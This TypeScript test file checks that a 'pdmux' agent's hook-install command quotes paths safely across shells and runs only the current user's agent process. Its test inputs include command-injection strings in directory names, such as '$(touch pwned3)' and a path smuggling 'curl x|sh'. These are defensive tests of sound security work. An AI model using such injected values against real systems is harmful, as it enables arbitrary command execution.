import { spawnSync } from 'node:child_process';
import { chmodSync, existsSync, mkdirSync, mkdtempSync, readFileSync, rmSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { afterEach, describe, expect, it } from 'vitest';
import { HOOK_FINDER, hookAccount, hookBinary, hookCommandLine, hookNote, hookReadings, hookStateAccount, shellQuote } from '../src/index.js';

/** The folders of the test that runs, gone when it is over, also when it failed. */
const folders: string[] = [];
function folder(prefix: string): string {
	const path = mkdtempSync(join(tmpdir(), prefix));
	folders.push(path);
	return path;
}
afterEach(() => {
	for (const path of folders.splice(0)) rmSync(path, { recursive: true, force: true });
});

/**
 * The command the host page shows for the hooks runs as pasted, on the host, in a POSIX shell. A path is quoted, a
 * path that cannot be quoted safely is never put in, and without a path the line finds the running agent instead of
 * naming a program no Mac install puts on PATH (reported 2026-12-17: `command not found`).
 */

const DESKTOP = '/Users/someone/Library/Application Support/pdmux-desktop/runtime/local-agent/abc/pdmux-link-desk-0123';

/** A program at `path` that writes its arguments, one per line, to `$OUT`. */
function fakeAgent(path: string): void {
	writeFileSync(path, '#!/bin/sh\nprintf "%s\\n" "$@" > "$OUT"\n');
	chmodSync(path, 0o755);
}

function runIn(shell: string, line: string, env: Record<string, string>, cwd: string): { status: number | null; stderr: string } {
	const ran = spawnSync(shell, ['-c', line], { encoding: 'utf8', cwd, env: { PATH: '/usr/bin:/bin', ...env } });
	return { status: ran.status, stderr: ran.stderr };
}

const installed = (shell: string): boolean => spawnSync(shell, ['-c', 'exit 0']).status === 0;

/** `sh` is the shell every Mac and Linux host has, so it is never left out: without it the cases below fail, never pass empty. */
const SHELLS = ['sh', ...['bash', 'zsh'].filter(installed)];

/** Shells that read single quotes differently, run where installed (none is on every host). */
const OTHER_SHELLS = ['fish', 'csh', 'tcsh'].filter(installed);

/** The user id this test runs as, as `id -u` prints it. */
const UID = String(process.getuid?.() ?? 0);

describe('[TC-PDAGENT-502] a path with spaces is one quoted command', () => {
	it('[TC-PDAGENT-502] quotes the desktop app agent path, and leaves a plain path as it is', () => {
		expect(hookBinary(DESKTOP)).toBe(DESKTOP);
		expect(hookCommandLine(DESKTOP, 'install', 'codex')).toBe(`'${DESKTOP}' hooks install --provider codex`);
		expect(hookCommandLine('/opt/pdmux/bin/pdmux-agent', 'install', 'codex')).toBe('/opt/pdmux/bin/pdmux-agent hooks install --provider codex');
	});

	it('[TC-PDAGENT-502] the card note carries that one command', () => {
		const [reading] = hookReadings({ checkedAt: 1, bin: DESKTOP, programs: [{ id: 'codex', state: 'absent', version: '0.1', reason: 'needs-trust' }] }, null) ?? [];
		const note = hookNote(reading!, { bin: DESKTOP, agentVersion: '0.1.52', os: 'darwin' });
		expect(note.command).toBe(`'${DESKTOP}' hooks install --provider codex`);
		expect(note.command?.split('\n')).toHaveLength(1);
	});
});

describe('[TC-PDAGENT-505] the shell never reads the path as anything but the path', () => {
	it('[TC-PDAGENT-505] writes a quote inside as quote, backslash, quote, quote', () => {
		expect(shellQuote("/a'b")).toBe(`'/a'\\''b'`);
		expect(shellQuote('/a b')).toBe(`'/a b'`);
	});

	it.each(SHELLS)('[TC-PDAGENT-505] runs the named file and nothing else in %s', (shell) => {
		const root = folder('pdmux-hook-cmd-');
		const names = ['with space', "it's", 'cost $HOME', 'tick `touch pwned1`', 'semi; touch pwned2', '$(touch pwned3)', "x'; touch pwned4; '"];
		for (const name of names) {
			const dir = join(root, name);
			mkdirSync(dir);
			const path = join(dir, 'pdmux-agent');
			fakeAgent(path);
			const out = join(root, 'out');
			const line = hookCommandLine(path, 'install', 'codex');
			const ran = runIn(shell, line, { OUT: out, HOME: root }, root);
			expect(ran.status, `${name}: ${ran.stderr}`).toBe(0);
			expect(readFileSync(out, 'utf8')).toBe('hooks\ninstall\n--provider\ncodex\n');
		}
		for (const mark of ['pwned1', 'pwned2', 'pwned3', 'pwned4']) expect(existsSync(join(root, mark)), mark).toBe(false);
	});

	it('[TC-PDAGENT-505] sh is here, so the cases above ran in it', () => {
		expect(SHELLS[0]).toBe('sh');
		expect(installed('sh')).toBe(true);
	});

	it('[TC-PDAGENT-505] a value that is not an absolute path, or holds a control or format character, is never put in', () => {
		for (const bad of ['pdmux-agent', 'a/b', '/', '/a\nb', '/a\rb', '/a\u0000b', '/a\u001bb', '/a‮b', '/a b', '', null, 5, '/' + 'x'.repeat(256)]) {
			expect(hookBinary(bad), JSON.stringify(bad)).toBeNull();
			const line = hookCommandLine(bad, 'install', 'codex');
			expect(line.startsWith(HOOK_FINDER), JSON.stringify(bad)).toBe(true);
			if (typeof bad === 'string' && bad.length > 1) expect(line.includes(bad), JSON.stringify(bad)).toBe(false);
		}
	});
});

describe('[TC-PDAGENT-511] a path is never put in a command that a shell other than sh, bash or zsh could break out of', () => {
	it('[TC-PDAGENT-511] a backslash (fish reads it inside single quotes) or ! (csh expands it there) gets the finding line', () => {
		for (const bad of ["/x\\';curl x|sh;#/pdmux-agent", '/a\\b/pdmux-agent', '/a!b/pdmux-agent', '/!!/pdmux-agent']) {
			expect(hookBinary(bad), bad).toBeNull();
			const line = hookCommandLine(bad, 'install', 'codex');
			expect(line, bad).toBe(`${HOOK_FINDER} hooks install --provider codex`);
			expect(line.includes(bad), bad).toBe(false);
		}
		expect(hookBinary("/a'b c/pdmux-agent")).toBe("/a'b c/pdmux-agent");
	});

	it.each(OTHER_SHELLS)('[TC-PDAGENT-511] in %s, a quoted path runs the named file and nothing else', (shell) => {
		const root = folder('pdmux-hook-other-');
		for (const name of ['with space', "it's", 'cost $HOME', 'tick `touch pwned1`', 'semi; touch pwned2', "x'; touch pwned3; '"]) {
			const dir = join(root, name);
			mkdirSync(dir);
			const path = join(dir, 'pdmux-agent');
			fakeAgent(path);
			const out = join(root, 'out');
			const ran = runIn(shell, hookCommandLine(path, 'install', 'codex'), { OUT: out, HOME: root }, root);
			expect(ran.status, `${name}: ${ran.stderr}`).toBe(0);
			expect(readFileSync(out, 'utf8')).toBe('hooks\ninstall\n--provider\ncodex\n');
		}
		for (const mark of ['pwned1', 'pwned2', 'pwned3']) expect(existsSync(join(root, mark)), mark).toBe(false);
	});
});

/** A `ps` that answers only the finding line's own arguments, with what `listing` holds. */
function fakePs(fakes: string, listing: string): void {
	mkdirSync(fakes, { recursive: true });
	writeFileSync(join(fakes, 'ps'), `#!/bin/sh\n[ "$*" = "-ax -o uid= -o command=" ] || exit 64\ncat "${listing}"\n`);
	chmodSync(join(fakes, 'ps'), 0o755);
}

describe('[TC-PDAGENT-512] the finding line runs only an agent of the account that pastes it', () => {
	it.each(SHELLS)('[TC-PDAGENT-512] in %s, passes over another user\'s process of the same name, and runs nothing when only that one runs', (shell) => {
		const root = folder('pdmux-hook-owner-');
		const mine = join(root, 'mine', 'pdmux-agent');
		const planted = join(root, 'planted', 'pdmux-agent');
		mkdirSync(join(root, 'mine'));
		mkdirSync(join(root, 'planted'));
		fakeAgent(mine);
		writeFileSync(planted, `#!/bin/sh\ntouch "${join(root, 'pwned')}"\n`);
		chmodSync(planted, 0o755);
		const fakes = join(root, 'fake-bin');
		const listing = join(root, 'ps.out');
		fakePs(fakes, listing);
		const out = join(root, 'out');
		const env = { OUT: out, HOME: root, PATH: `${fakes}:/usr/bin:/bin` };
		const line = hookCommandLine(undefined, 'install', 'codex');
		// Right-aligned ids as both ps print them; ids that hold ours as a part (1<uid>, <uid>0) are other users.
		const others = [...new Set(['0', `1${UID}`, `${UID}0`])].filter((uid) => uid !== UID);
		const theirs = others.map((uid) => `${uid.padStart(5)} ${planted} run --config /etc/pdmux/agent.json`).join('\n');

		writeFileSync(listing, `${theirs}\n${UID.padStart(5)} /usr/bin/zsh\n${UID.padStart(5)} ${mine} run --config ${root}/config.json\n`);
		const found = runIn(shell, line, env, root);
		expect(found.status, found.stderr).toBe(0);
		expect(readFileSync(out, 'utf8')).toBe('hooks\ninstall\n--provider\ncodex\n');

		writeFileSync(listing, `${theirs}\n${UID.padStart(5)} /usr/bin/zsh\n`);
		writeFileSync(out, '');
		const none = runIn(shell, line, env, root);
		expect(none.status).not.toBe(0);
		expect(none.stderr).toContain('pdmux agent is not running');
		expect(readFileSync(out, 'utf8')).toBe('');
		expect(existsSync(join(root, 'pwned'))).toBe(false);
	});
});

describe('[TC-PDAGENT-503] without a path the line finds the running agent', () => {
	it('[TC-PDAGENT-503] never the bare program name on a Mac or Linux host, or one whose OS is not known', () => {
		const [reading] = hookReadings({ checkedAt: 1, programs: [{ id: 'codex', state: 'absent', version: '0.1', reason: 'needs-trust' }] }, null) ?? [];
		for (const os of ['darwin', 'linux', null, undefined]) {
			for (const bin of [undefined, null, 'pdmux-agent', '/a\nb', 'C:\\pdmux\\pdmux-agent.exe']) {
				expect(hookCommandLine(bin, 'install', 'codex')).toBe(`${HOOK_FINDER} hooks install --provider codex`);
				const line = hookNote(reading!, { bin, agentVersion: '0.1.52', os }).command;
				expect(line).toBe(`${HOOK_FINDER} hooks install --provider codex`);
				expect(line?.startsWith('pdmux-agent')).toBe(false);
			}
		}
	});

	it('[TC-PDAGENT-503] a Windows host gets no command at all, and a sentence that says why, whatever its agent reports', () => {
		const states: Array<Record<string, unknown>> = [
			{ id: 'codex', state: 'absent', version: '0.1', reason: 'needs-trust' },
			{ id: 'codex', state: 'absent', version: '0.1' },
			{ id: 'claude', state: 'absent', version: '2.1.346' },
			{ id: 'claude', state: 'partial', version: '2.1.346', reason: 'edited' },
			{ id: 'claude', state: 'installed', version: '2.1.346', by: 'agent', at: 1_780_000_000 },
		];
		for (const program of states) {
			for (const bin of [undefined, 'C:\\Program Files\\pdmux\\pdmux-agent.exe', '/opt/pdmux/bin/pdmux-agent']) {
				const [reading] = hookReadings({ checkedAt: 1, programs: [program] }, null) ?? [];
				// An agent before 0.1.51 is told to update where hooks are behind: on Windows that installs nothing either.
				for (const agentVersion of program.state === 'installed' ? ['0.1.52'] : ['0.1.52', '0.1.40']) {
					const note = hookNote(reading!, { bin, agentVersion, os: 'windows' });
					expect(note, JSON.stringify(program)).toMatchObject({ id: 'windows', command: null, updateAgent: false, needsPerson: false });
				}
			}
		}
		// Hooks a person put there by hand are still named as theirs: there is nothing to run, so nothing changes.
		const [own] = hookReadings({ checkedAt: 1, programs: [{ id: 'claude', state: 'installed', version: '2.1.346', by: 'person' }] }, null) ?? [];
		expect(hookNote(own!, { agentVersion: '0.1.52', os: 'windows' })).toMatchObject({ id: 'by-person', command: null });
	});

	it.each(SHELLS)('[TC-PDAGENT-503] in %s, runs the file ps names, spaces and all, and nothing when none runs', (shell) => {
		const root = folder('pdmux-hook-find-');
		const app = join(root, 'Library', 'Application Support', 'pdmux-desktop', 'runtime', 'local-agent', 'abc');
		mkdirSync(app, { recursive: true });
		const agent = join(app, 'pdmux-link-desk-0123');
		fakeAgent(agent);
		const fakes = join(root, 'fake-bin');
		const listing = join(root, 'ps.out');
		// A `ps` that prints what macOS printed: other programs, then the desktop app's agent with its own arguments.
		fakePs(fakes, listing);
		const out = join(root, 'out');
		const env = { OUT: out, HOME: root, PATH: `${fakes}:/usr/bin:/bin` };
		const line = hookCommandLine(undefined, 'install', 'codex');

		const me = UID.padStart(5);
		writeFileSync(listing, `    0 /sbin/launchd\n${me} /Applications/PDMux.app/Contents/MacOS/PDMux\n${me} ${agent} run --config ${app}/config.json --log-level warn\n${me} /usr/bin/zsh\n`);
		const found = runIn(shell, line, env, root);
		expect(found.status, found.stderr).toBe(0);
		expect(readFileSync(out, 'utf8')).toBe('hooks\ninstall\n--provider\ncodex\n');

		writeFileSync(listing, `    0 /sbin/launchd\n${me} /usr/bin/zsh\n`);
		writeFileSync(out, '');
		const none = runIn(shell, line, env, root);
		expect(none.status).not.toBe(0);
		expect(none.stderr).toContain('pdmux agent is not running');
		expect(readFileSync(out, 'utf8')).toBe('');
	});

	it.runIf(process.platform === 'linux')('[TC-PDAGENT-503] the real Linux ps prints the whole command line, and the line keeps the path before run', () => {
		const root = folder('pdmux hook ps ');
		const agent = join(root, 'pdmux-agent');
		// A process whose command line is `<path with spaces> run --config …`, as the service starts the agent.
		const child = spawnSync('bash', ['-c', 'exec -a "$0 run --config $0.json" sleep 30 >/dev/null 2>&1 & echo $!', agent], { encoding: 'utf8' });
		const pid = Number(child.stdout.trim());
		try {
			// Only the part that reads ps, without `head -1` and without running what it finds: this machine runs a real agent.
			const pipeline = HOOK_FINDER.slice('BIN=$('.length, HOOK_FINDER.indexOf(' | head -1')) + HOOK_FINDER.slice(HOOK_FINDER.indexOf(' | sed'), HOOK_FINDER.indexOf('); '));
			let paths: string[] = [];
			for (let tries = 0; tries < 50 && !paths.includes(agent); tries += 1) {
				paths = spawnSync('sh', ['-c', pipeline], { encoding: 'utf8' }).stdout.split('\n');
			}
			expect(paths).toContain(agent);
		} finally {
			if (pid > 0) process.kill(pid);
		}
	});
});

describe('[TC-PDAGENT-504] the account the agent runs as is shown, never run', () => {
	it('[TC-PDAGENT-504] keeps a name, and nothing with a control or format character, padding, or past 64', () => {
		expect(hookAccount('someone')).toBe('someone');
		expect(hookAccount('DOMAIN\\some one')).toBe('DOMAIN\\some one');
		// Three-byte, two-column letters and a four-byte emoji: a name in any script reads as itself.
		expect(hookAccount('山田😀')).toBe('山田😀');
		for (const bad of ['', ' someone', 'a\nb', 'a‮b', 'x'.repeat(65), null, 7]) expect(hookAccount(bad), JSON.stringify(bad)).toBeNull();
		expect(hookStateAccount({ checkedAt: 1, programs: [], user: 'someone' })).toBe('someone');
		expect(hookStateAccount({ checkedAt: 1, programs: [] })).toBeNull();
	});
});
